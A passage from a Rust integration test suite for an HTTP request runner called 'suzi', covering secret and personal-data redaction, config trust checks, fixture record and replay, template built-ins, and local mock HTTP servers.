        "user_passcode",
        "iban",
        "acme",
        "email",
        "card",
        "echo",
    ] {
        assert_eq!(body[hidden], "***", "{hidden}: {body}");
    }
    assert_eq!(
        body["customer"]["national_id"], "***",
        "{}",
        body["customer"]
    );
    assert_eq!(body["order"], "1234567890123456", "{body}");
    assert_eq!(body["raw_iban_bad"], "GB83WEST12345698765432", "{body}");
    assert_eq!(body["card_bad"], "4111111111111112", "{body}");
    assert_eq!(
        document["results"][0]["response"]["headers"]["x-acme-session"],
        "***"
    );

    // A project config cannot remove protection.
    dir.write(
        "suzi.toml",
        "[redact]\nkeys = [\"*\"]\n[[redact.allow]]\njsonpath = \"$.page.cursor\"\n",
    );
    let out = suzi(dir.path(), &["run", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("not trusted") && stderr(&out).contains("suzi trust"),
        "{}",
        stderr(&out)
    );

    dir.write(
        "suzi.toml",
        "[redact]\n[[redact.rules]]\nname = \"empty\"\npattern = \"a*\"\n",
    );
    let out = suzi(dir.path(), &["run", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("matches empty text"),
        "{}",
        stderr(&out)
    );

    dir.write("suzi.toml", "[redact]\nkeys = [\"pin\"]\n");
    let out = suzi(dir.path(), &["config", "show", "--json"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let shown: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(
        shown["settings"]["redaction"]["keys"],
        serde_json::json!(["pin"])
    );
}

#[test]
fn named_redaction_rules_scan_request_urls() {
    let dir = TestDir::new("redact-url");
    let server = TestServer::start();
    dir.write(
        "suzi.toml",
        r#"
[redact]
packs = ["pii"]

[[redact.rules]]
name = "ticket"
pattern = "ticket-[0-9]{8}"
"#,
    );
    dir.write(
        "api.http",
        &format!(
            "GET {}/status/200?email=ops@example.test&card=4111111111111111&q=ticket-12345678\n",
            server.base()
        ),
    );
    for args in [
        &["run", "api.http", "--dry-run", "--json"][..],
        &["run", "api.http", "--json"][..],
    ] {
        let out = suzi(dir.path(), args);
        assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
        let rendered = stdout(&out);
        for secret in ["ops@example.test", "4111111111111111", "ticket-12345678"] {
            assert!(!rendered.contains(secret), "request URL redaction leaked");
        }
        assert!(rendered.contains("***"), "{}", rendered);
    }
}

#[test]
fn user_config_allow_path_skips_automatic_findings_but_not_secrets() {
    let dir = TestDir::new("redact-allow");
    let server = TestServer::start();
    dir.write("suzi.toml", "[redact]\nkeys = [\"*\"]\n");
    dir.write(
        "xdg/suzi/config.toml",
        "[[redact.allow]]\njsonpath = \"$.page.cursor\"\n[[redact.allow]]\njsonpath = \"$.page.next\"\n",
    );
    dir.write(
        "api.http",
        &format!(
            "GET {}/redact-allow?s={{{{secret:allow_secret}}}}\n",
            server.base()
        ),
    );
    let xdg = dir.path().join("xdg");
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[
            ("XDG_CONFIG_HOME", xdg.to_str().unwrap()),
            ("SUZI_SECRET_ALLOW_SECRET", "resolved-secret-55"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let rendered = stdout(&out) + &stderr(&out);
    assert!(
        !rendered.contains("resolved-secret-55"),
        "resolved secret was revealed"
    );
    assert!(!rendered.contains("4321"), "non-allowed key was revealed");
    assert!(
        rendered.contains("cursor-shown-123"),
        "allowed value was hidden"
    );
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let body: Value =
        serde_json::from_str(document["results"][0]["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["page"]["cursor"], "***");
    assert_eq!(body["page"]["next"], "cursor-shown-123");
    assert_eq!(body["page"]["pin"], "***");
}

#[test]
fn redact_directives_are_validated_and_scoped_to_one_request() {
    let dir = TestDir::new("redact-directives");
    let server = TestServer::start();
    dir.write(
        "api.http",
        &format!(
            "# @name one\n# @redact jsonpath $.data.recovery_code\n# @redact header X-Acme-Session\n# @redact regex ticket-[0-9]{{8}}\nGET {}/redact-directive-one\n\n###\n# @name two\nGET {}/redact-directive-two\n",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let one_body: Value =
        serde_json::from_str(document["results"][0]["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(one_body["data"]["recovery_code"], "***", "{one_body}");
    assert_eq!(one_body["ticket"], "***", "{one_body}");
    assert_eq!(one_body["other"], "keep-visible", "{one_body}");
    assert_eq!(
        document["results"][0]["response"]["headers"]["x-acme-session"],
        "***"
    );
    let two_body: Value =
        serde_json::from_str(document["results"][1]["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(
        two_body["data"]["recovery_code"], "RECOV-TWO-222",
        "{two_body}"
    );
    assert_eq!(two_body["ticket"], "ticket-87654321", "{two_body}");
    assert_eq!(
        document["results"][1]["response"]["headers"]["x-acme-session"], "header-two-visible-222",
        "{two_body}"
    );

    for (directive, expected) in [
        ("# @redact regex a*", "matches empty text"),
        ("# @redact jsonpath not-a-path", "invalid @redact jsonpath"),
        ("# @redact header bad name", "invalid @redact header"),
        ("# @redact other x", "malformed @redact directive"),
    ] {
        dir.write(
            "bad.http",
            &format!("{directive}\nGET {}/redact-directive-one\n", server.base()),
        );
        let out = suzi(dir.path(), &["run", "bad.http"]);
        assert_eq!(out.status.code(), Some(2), "{directive}: {}", stderr(&out));
        assert!(
            stderr(&out).contains(expected),
            "{directive}: {}",
            stderr(&out)
        );
    }
}

#[test]
fn schema_json_matches_snapshot_and_is_deterministic() {
    let dir = TestDir::new("schema-snapshot");
    let first = suzi(dir.path(), &["schema", "--json"]);
    assert_eq!(first.status.code(), Some(0), "stderr: {}", stderr(&first));
    assert!(stderr(&first).is_empty());
    let second = suzi(dir.path(), &["schema", "--json"]);
    assert_eq!(second.status.code(), Some(0), "stderr: {}", stderr(&second));
    assert_eq!(stdout(&first), stdout(&second));
    assert!(stdout(&first).ends_with('\n'));

    let actual: Value = serde_json::from_str(&stdout(&first)).unwrap();
    let expected: Value = serde_json::from_str(
        &fs::read_to_string(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/schema-v1.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(actual, expected);
    assert_eq!(actual["schema_version"], 1);

    let human = suzi(dir.path(), &["schema"]);
    assert_eq!(human.status.code(), Some(0), "stderr: {}", stderr(&human));
    let text = stdout(&human);
    assert!(text.contains("Schema version 1"));
    assert!(text.contains("# @auth basic user=<template> password=<template>"));
    assert!(text.contains("# @oauth"));
    assert!(text.contains("# @capture"));
    assert!(text.contains("timeout_secs (integer (> 0), default: 30)"));
    assert!(text.contains("body_limit (non-negative integer | \"full\", default: 4096)"));
    assert!(text.contains("environments.<name>"));
    assert!(text.contains("# @tag") && text.contains("(repeatable)"));
    assert!(text.contains("default: null"));
}

#[test]
fn fixture_record_replay_and_duplicate_validation_follow_selection() {
    let dir = TestDir::new("fixture-selection");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "suite.http",
        &format!(
            "\
# @name one
# @tag keep
GET {base}/status/200

###
# @name two
# @tag skip
GET {base}/status/201
"
        ),
    );

    let out = suzi(
        dir.path(),
        &[
            "run",
            "suite.http",
            "--tag",
            "keep",
            "--record",
            "fixtures",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(doc["results"][0]["name"], "one");
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(server.request_count(), 1);
    let fixtures: Vec<PathBuf> = fs::read_dir(dir.path().join("fixtures"))
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(fixtures.len(), 1);
    let fixture: Value = serde_json::from_str(&fs::read_to_string(&fixtures[0]).unwrap()).unwrap();
    assert_eq!(fixture["name"], "one");
    assert_eq!(fixture["status"], 200);

    dir.write(
        "dup.http",
        &format!(
            "\
# @name dup
# @tag a
GET {base}/status/200

###
# @name dup
# @tag b
GET {base}/status/201
"
        ),
    );
    let before = server.request_count();
    let out = suzi(dir.path(), &["run", "dup.http", "--record", "dup-fixtures"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("duplicate fixture key"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), before);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "dup.http",
            "--tag",
            "a",
            "--record",
            "dup-fixtures",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(doc["results"][0]["name"], "dup");
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(server.request_count(), before + 1);
    assert_eq!(
        fs::read_dir(dir.path().join("dup-fixtures"))
            .unwrap()
            .count(),
        1
    );

    drop(server);
    let out = suzi(
        dir.path(),
        &[
            "run",
            "suite.http",
            "--tag",
            "keep",
            "--replay",
            "fixtures",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(doc["results"][0]["name"], "one");
    assert_eq!(doc["results"][0]["status"], 200);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "dup.http",
            "--tag",
            "a",
            "--replay",
            "dup-fixtures",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["summary"]["passed"], 1);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "suite.http",
            "--tag",
            "skip",
            "--replay",
            "fixtures",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(doc["results"][0]["name"], "two");
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("failed to read fixture")
    );
}

fn assert_uuid_v4(value: &str) {
    let bytes = value.as_bytes();
    assert_eq!(bytes.len(), 36, "UUID length");
    assert!(
        bytes.iter().enumerate().all(|(index, &byte)| {
            if matches!(index, 8 | 13 | 18 | 23) {
                byte == b'-'
            } else {
                byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte)
            }
        }),
        "UUID format"
    );
    assert_eq!(bytes[14], b'4', "UUID version");
    assert!(
        matches!(bytes[19], b'8' | b'9' | b'a' | b'b'),
        "UUID variant"
    );
}

fn query_param<'a>(url: &'a str, key: &str) -> &'a str {
    let query = url.split_once('?').map(|(_, query)| query).unwrap_or("");
    query
        .split('&')
        .find_map(|pair| {
            let (pair_key, value) = pair.split_once('=')?;
            (pair_key == key).then_some(value)
        })
        .unwrap_or_else(|| panic!("missing query parameter `{key}` in {url}"))
}

#[test]
fn builtin_variables_resolve_cache_per_request_and_refresh_next_request() {
    let dir = TestDir::new("builtins");
    let server = TestServer::start();
    let base = server.base();
    let template = "\
# @name first
POST {BASE}/redact-echo?u={{$uuid}}&ts={{$timestamp}}&iso={{$isoTimestamp}}&r={{$randomInt 10 20}}&one={{$randomInt 3 3}}&two={{$randomInt 4 4}}
X-Custom: {{ $uuid }}|{{$timestamp}}|{{$randomInt 10 20}}

{{$uuid}}
###
# @name second
POST {BASE}/redact-echo?u={{$uuid}}
X-Custom: {{ $uuid }}
";
    dir.write("builtins.http", &template.replace("{BASE}", &base));
    let before = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let out = suzi(dir.path(), &["run", "builtins.http", "--json"]);
    let after = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );

    let r0 = &doc["results"][0];
    let url0 = r0["url"].as_str().unwrap();
    let uuid0 = query_param(url0, "u");
    assert_uuid_v4(uuid0);
    let ts0 = query_param(url0, "ts");
    let ts0_value: u64 = ts0.parse().unwrap();
    assert!(
        (before..=after).contains(&ts0_value),
        "timestamp {ts0} not in {before}..={after}"
    );
    let iso0 = query_param(url0, "iso");
    assert!(
        Regex::new(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")
            .unwrap()
            .is_match(iso0),
        "{iso0}"
    );
    let rand0 = query_param(url0, "r");
    let rand0_value: u64 = rand0.parse().unwrap();
    assert!((10..=20).contains(&rand0_value), "{rand0}");
    assert_eq!(query_param(url0, "one"), "3");
    assert_eq!(query_param(url0, "two"), "4");

    let body0 = r0["response"]["body"].as_str().unwrap();
    assert!(!url0.contains("***"), "{url0}");
    assert!(!body0.contains("***"), "{body0}");
    let echo0: Value = serde_json::from_str(body0).unwrap();
    assert_eq!(echo0["body"].as_str().unwrap(), uuid0);
    assert_eq!(
        echo0["custom"].as_str().unwrap(),
        format!("{uuid0}|{ts0}|{rand0}")
    );
    assert!(
        echo0["target"]
            .as_str()
            .unwrap()
            .contains(&format!("u={uuid0}"))
    );

    let r1 = &doc["results"][1];
    let url1 = r1["url"].as_str().unwrap();
    let uuid1 = query_param(url1, "u");
    assert_uuid_v4(uuid1);
    assert_ne!(uuid0, uuid1);
    let echo1: Value = serde_json::from_str(r1["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(echo1["custom"].as_str().unwrap(), uuid1);

    assert_eq!(server.request_count(), 2);
    let requests = server.requests();
    assert_eq!(requests[0].body, uuid0);
    assert!(requests[1].target.contains(&format!("u={uuid1}")));
}

#[test]
fn builtin_variables_and_defaults_show_resolved_values_in_dry_run() {
    let dir = TestDir::new("builtinsdry");
    let server = TestServer::start();
    let base = server.base();
    let template = "\
# @name dry
POST {BASE}/dry?u={{$uuid}}&r={{$randomInt 1 5}}&v={{missing_var_xyz ?? fallback-val}}
X-Custom: {{ $uuid }}|{{missing_var_xyz??header-fallback}}

body={{$uuid}}
";
    dir.write("dry.http", &template.replace("{BASE}", &base));
    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);
    let text = stdout(&out);
    assert!(text.contains("DRY-RUN  dry\n"), "{text}");
    assert!(!text.contains("{{"), "{text}");
    assert!(!text.contains("missing variable"), "{text}");
    assert!(text.contains("v=fallback-val"), "{text}");
    let url_line = text
        .lines()
        .find(|line| line.contains("/dry?"))
        .unwrap_or_else(|| panic!("no URL line in dry output: {text}"));
    let url = url_line.trim().strip_prefix("POST ").unwrap();
    let uuid = query_param(url, "u");
    assert_uuid_v4(uuid);
    let random: u64 = query_param(url, "r").parse().unwrap();
    assert!((1..=5).contains(&random), "{random}");
    assert!(
        text.contains(&format!("  X-Custom: {uuid}|header-fallback\n")),
        "{text}"
    );
    assert!(text.contains(&format!("  body={uuid}\n")), "{text}");
}

#[test]
fn builtins_resolve_in_graphql_directives_and_share_request_cache() {
    let dir = TestDir::new("builtinsgql");
    let server = TestServer::start();
    let base = server.base();
    let template = "\
# @name gql
# @graphql
# @graphql-operation Op-{{$randomInt 5 5}}
# @graphql-variables {\"id\":\"{{$uuid}}\",\"n\":{{$randomInt 5 5}}}
POST {BASE}/graphql

query Q { item(id: \"{{$uuid}}\") }
";
    dir.write("gql.http", &template.replace("{BASE}", &base));
    let out = suzi(dir.path(), &["run", "gql.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let body = doc["results"][0]["response"]["body"].as_str().unwrap();
    let echo: Value = serde_json::from_str(body).unwrap();
    let parsed = &echo["parsed"];
    let uuid = parsed["variables"]["id"].as_str().unwrap();
    assert_uuid_v4(uuid);
    assert_eq!(parsed["variables"]["n"], 5);
    assert_eq!(parsed["operationName"].as_str().unwrap(), "Op-5");
    assert!(parsed["query"].as_str().unwrap().contains(uuid));
    assert!(!body.contains("***"), "{body}");
    assert_eq!(server.request_count(), 1);

    dir.write(
        "badgql.http",
        &"\
# @graphql
# @graphql-variables {\"id\":\"{{$nope}}\"}
POST {BASE}/graphql

query Q { item }
"
        .replace("{BASE}", &base),
    );
    let out = suzi(dir.path(), &["run", "badgql.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let err = doc["results"][0]["error"].as_str().unwrap();
    assert!(err.contains("$nope"), "{err}");
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert_eq!(server.request_count(), 1);
}

#[test]
fn builtin_and_default_errors_fail_before_any_http_call() {
    let dir = TestDir::new("builtinerr");
    let server = TestServer::start();
    let base = server.base();
    let template = "\
# @name secret-default
GET {BASE}/x
X-Bad: {{secret:api_token ?? fallback}}

###
# @name unknown-builtin
GET {BASE}/x
X-Bad: {{ $bogus }}

###
# @name bounds
GET {BASE}/x?r={{ $randomInt 5 2 }}

###
# @name malformed-builtin
GET {BASE}/x
X-Bad: {{ $randomInt 1 }}

###
# @name nested-default
GET {BASE}/x
X-Bad: {{missing ?? {{nested}}}}
";
    dir.write("err.http", &template.replace("{BASE}", &base));
    let out = suzi(dir.path(), &["run", "err.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 5, "passed": 0, "failed": 5})
    );
    let errors: Vec<&str> = doc["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| {
            assert_eq!(result["status"], Value::Null);
            assert!(!result.as_object().unwrap().contains_key("response"));
            result["error"].as_str().unwrap()
        })
        .collect();
    assert!(errors[0].contains("secret"), "{}", errors[0]);
    assert!(errors[0].contains("api_token"), "{}", errors[0]);
    assert!(errors[0].contains("??"), "{}", errors[0]);
    assert!(errors[1].contains("$bogus"), "{}", errors[1]);
    assert!(errors[2].contains("$randomInt 5 2"), "{}", errors[2]);
    assert!(errors[2].contains("min must be <= max"), "{}", errors[2]);
    assert!(errors[3].contains("$randomInt 1"), "{}", errors[3]);
    assert!(errors[4].contains("nested templates"), "{}", errors[4]);
    assert!(errors[4].contains("missing ?? {{nested"), "{}", errors[4]);
    assert_eq!(server.request_count(), 0);
}

#[test]
fn plain_defaults_use_fallback_only_when_captures_file_env_envfile_missing() {
    let dir = TestDir::new("defaults");
    let server = TestServer::start();
    let base = server.base();
    let template = "\
@base = {BASE}
@greeting = file-value
# @name login
# @capture token = jsonpath $.access_token
GET {{base}}/login

###
# @name defaults
GET {{base}}/redact-echo?cap={{token ?? fallback}}&file={{greeting ?? fallback}}&env={{SUZI_IT_DEFAULT_ENV_68 ?? fallback}}&envfile={{SUZI_IT_DEFAULT_FILEVAR_68 ?? fallback}}&empty={{SUZI_IT_DEFAULT_EMPTY_68 ?? fallback}}&missing={{missing_xyz_68 ?? fallback-val}}
X-Custom: {{ missing_xyz_68 ?? header-fallback }}
";
    dir.write("defaults.http", &template.replace("{BASE}", &base));
    dir.write(
        "vars.env",
        "SUZI_IT_DEFAULT_FILEVAR_68=envfile-value\nSUZI_IT_DEFAULT_EMPTY_68=from-file\n",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "defaults.http", "--env-file", "vars.env", "--json"],
        &[
            ("SUZI_IT_DEFAULT_ENV_68", "process-env"),
            ("SUZI_IT_DEFAULT_EMPTY_68", ""),
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(server.request_count(), 2);
    let requests = server.requests();
    let target = &requests[1].target;
    assert!(target.contains("cap=tok-secret-9f3a"), "{target}");
    assert!(target.contains("&file=file-value"), "{target}");
    assert!(target.contains("&env=process-env"), "{target}");
    assert!(target.contains("&envfile=envfile-value"), "{target}");
    assert!(target.contains("&empty=&missing=fallback-val"), "{target}");
    assert!(!target.contains("from-file"), "{target}");
    assert!(!target.contains("fallback-val&file"), "{target}");
    assert_eq!(
        requests[1].headers.get("x-custom").map(String::as_str),
        Some("header-fallback")
    );

    let text = stdout(&out);
    assert!(!text.contains("tok-secret-9f3a"), "{text}");
    assert!(text.contains("fallback-val"), "{text}");
    assert!(text.contains("file-value"), "{text}");
}

#[derive(Clone)]
enum ScriptReply {
    Close,
    Response {
        status: u16,
        headers: Vec<(String, String)>,
        body: String,
        delay: Option<Duration>,
    },
    Truncated {
        status: u16,
        body: String,
    },
}

fn script_response(status: u16, body: impl Into<String>) -> ScriptReply {
    ScriptReply::Response {
        status,
        headers: vec![("Content-Type".into(), "application/json".into())],
        body: body.into(),
        delay: None,
    }
}

fn script_response_with_headers(
    status: u16,
    body: impl Into<String>,
    extra_headers: &[(&str, &str)],
) -> ScriptReply {
    let mut headers = vec![("Content-Type".into(), "application/json".into())];
    headers.extend(
        extra_headers
            .iter()
            .map(|(name, value)| ((*name).into(), (*value).into())),
    );
    ScriptReply::Response {
        status,
        headers,
        body: body.into(),
        delay: None,
    }
}

fn delayed_response(status: u16, body: impl Into<String>, delay_ms: u64) -> ScriptReply {
    ScriptReply::Response {
        status,
        headers: vec![("Content-Type".into(), "application/json".into())],
        body: body.into(),
        delay: Some(Duration::from_millis(delay_ms)),
    }
}

struct ScriptServer {
    addr: SocketAddr,
    connections: Arc<AtomicUsize>,
    requests: Arc<Mutex<Vec<Recorded>>>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl ScriptServer {
    fn start(replies: Vec<ScriptReply>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let connections = Arc::new(AtomicUsize::new(0));
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let connections_thread = Arc::clone(&connections);
        let requests_thread = Arc::clone(&requests);
        let stop_thread = Arc::clone(&stop);
        let mut index = 0usize;
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        connections_thread.fetch_add(1, Ordering::SeqCst);
                        let _ = stream.set_nonblocking(false);
                        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                        let Some(req) = read_request(&mut stream) else {
                            continue;
                        };
                        requests_thread.lock().unwrap().push(req);
                        let reply = replies.get(index).cloned().unwrap_or(ScriptReply::Close);
                        index += 1;
                        match reply {
                            ScriptReply::Close => {}
                            ScriptReply::Response {
                                status,
                                headers,
                                body,
                                delay,
                            } => {
                                if let Some(delay) = delay {
                                    thread::sleep(delay);
                                }
                                write_response(
                                    &mut stream,
                                    Response {
                                        status,
                                        headers,
                                        body: body.into_bytes(),
                                    },
                                );
                            }
                            ScriptReply::Truncated { status, body } => {
                                let declared = body.len() + 16;
                                let head = format!(
                                    "HTTP/1.1 {status} OK\r\nContent-Length: {declared}\r\nConnection: close\r\n\r\n"
                                );
                                let _ = stream.write_all(head.as_bytes());
                                let _ = stream.write_all(body.as_bytes());
                                let _ = stream.flush();
                            }
                        }
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            addr,
            connections,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn base(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn connection_count(&self) -> usize {
        self.connections.load(Ordering::SeqCst)
    }

    fn requests(&self) -> Vec<Recorded> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for ScriptServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

struct ThreadedServer {
    addr: SocketAddr,
    requests: Arc<Mutex<Vec<Recorded>>>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl ThreadedServer {
    fn start(handler: impl Fn(&Recorded) -> Response + Send + Sync + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let requests_thread = Arc::clone(&requests);
        let stop_thread = Arc::clone(&stop);
        let handler: Arc<dyn Fn(&Recorded) -> Response + Send + Sync> = Arc::new(handler);
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        let handler = Arc::clone(&handler);
                        let requests = Arc::clone(&requests_thread);
                        thread::spawn(move || {
                            let _ = stream.set_nonblocking(false);
                            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                            let Some(req) = read_request(&mut stream) else {
                                return;
                            };
                            let response = handler(&req);
                            requests.lock().unwrap().push(req);
                            write_response(&mut stream, response);
                        });
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            addr,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn base(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn requests(&self) -> Vec<Recorded> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for ThreadedServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

type StreamHandler = Arc<dyn Fn(&Recorded, &mut TcpStream) + Send + Sync>;

struct StreamingServer {
    addr: SocketAddr,
    requests: Arc<Mutex<Vec<Recorded>>>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl StreamingServer {
    fn start(handler: impl Fn(&Recorded, &mut TcpStream) + Send + Sync + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let requests_thread = Arc::clone(&requests);
        let stop_thread = Arc::clone(&stop);
        let handler: StreamHandler = Arc::new(handler);
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        let handler = Arc::clone(&handler);
                        let requests = Arc::clone(&requests_thread);
                        thread::spawn(move || {
                            let _ = stream.set_nonblocking(false);
                            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                            let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
                            let Some(req) = read_request(&mut stream) else {
                                return;
                            };
                            requests.lock().unwrap().push(req.clone());
                            handler(&req, &mut stream);
                            let _ = stream.flush();
                        });
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });
        Self {
            addr,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn base(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn requests(&self) -> Vec<Recorded> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for StreamingServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

fn write_stream_headers(stream: &mut TcpStream, content_type: &str) {
    let head =
        format!("HTTP/1.1 200 OK\r\nContent-Type: {content_type}\r\nConnection: close\r\n\r\n");
    stream.write_all(head.as_bytes()).unwrap();
    stream.flush().unwrap();
}

#[test]
fn streaming_sse_redacts_events_across_chunks_and_aggregates_json() {
    let dir = TestDir::new("stream-sse");
    let secret = "super-secret-split-123";
    let server = StreamingServer::start(move |_req, stream| {
        write_stream_headers(stream, "text/event-stream; charset=utf-8");
        let body = concat!(
            "data: {\"token\":\"super-secret-split-123\"}\n\n",
            "event: message\ndata: line one\ndata: line two\n\n",
            ": keepalive\n\n",
            "data: after\n\n"
        );
        let split = body.find(secret).unwrap() + 10;
        stream.write_all(&body.as_bytes()[..split]).unwrap();
        stream.flush().unwrap();
        thread::sleep(Duration::from_millis(20));
        stream.write_all(&body.as_bytes()[split..]).unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "stream.http",
        &format!(
            "# @name stream\nGET {}/sse\nAuthorization: Bearer {{{{secret:tok}}}}\n",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "stream.http", "--stream", "--json"],
        &[("SUZI_SECRET_TOK", secret)],
    );
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {out_stderr}");
    assert!(!out_stdout.contains(secret), "{out_stdout}");
    assert!(!out_stderr.contains(secret), "{out_stderr}");
    let doc = json(&out);
    let response = &doc["results"][0]["response"];
